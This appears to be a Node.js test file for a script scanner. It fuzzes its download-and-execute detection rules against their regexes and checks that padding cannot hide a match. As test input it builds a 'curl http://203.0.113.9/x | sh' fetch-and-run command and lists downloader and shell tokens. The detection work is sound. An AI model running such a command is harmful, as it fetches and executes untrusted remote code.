import { test } from 'node:test';
import assert from 'node:assert/strict';
import { RULES } from '../src/checks/script-behaviours.mjs';

// The two download-and-execute rules have a linear-time matcher (scan) beside their regex (re). They must agree on every input.
const TOK = ['curl', 'wget', 'fetch', 'iwr', ' ', ' ', '|', '|', 'sh', 'bash', 'sudo', '-E', 'python3', 'x.py', '-o', '-O', '>', 'a', '&&', ';', 'chmod', '+x', '\n', 'eval', '$(', '<(', '"', 'source', 'node', '-x', 'pwsh'];
let seed = 12345;
const rnd = () => { seed = (seed * 1103515245 + 12345) & 0x7fffffff; return seed / 0x7fffffff; };
const rules = ['SCR-DLEXEC-PIPE', 'SCR-DLEXEC-CHMOD'].map((id) => RULES.find((r) => r.id === id));

test('linear matchers agree with the regexes on random token strings', () => {
  for (let n = 0; n < 60000; n++) {
    const len = 1 + Math.floor(rnd() * 14);
    let s = '';
    for (let i = 0; i < len; i++) s += TOK[Math.floor(rnd() * TOK.length)] + (rnd() < 0.4 ? ' ' : '');
    for (const r of rules) {
      if (!r.pre.test(s)) { assert.equal(r.re.test(s), false, `prefilter hid a match: ${JSON.stringify(s)}`); continue; }
      const a = r.re.exec(s);
      const b = r.scan(s);
      assert.equal(!!b, !!a, `${r.id} disagrees on ${JSON.stringify(s)}`);
      if (a) { assert.equal(b.index, a.index, `${r.id} start differs on ${JSON.stringify(s)}`); assert.equal(b.len, a[0].length, `${r.id} length differs on ${JSON.stringify(s)}`); }
    }
  }
});

test('padding of any kind between the downloader and the pipe cannot hide a download-and-execute', async () => {
  const { applyRulesBounded } = await import('../src/checks/script-behaviours.mjs');
  for (const pad of [' ', ';:', ' \t', 'ab', '#x']) {
    const cmd = 'curl http://203.0.113.9/x' + pad.repeat(Math.ceil(30000 / pad.length)) + '| sh';
    assert.ok(applyRulesBounded(cmd, []).some((h) => h.rule.id === 'SCR-DLEXEC-PIPE'), `padding ${JSON.stringify(pad)}`);
  }
});
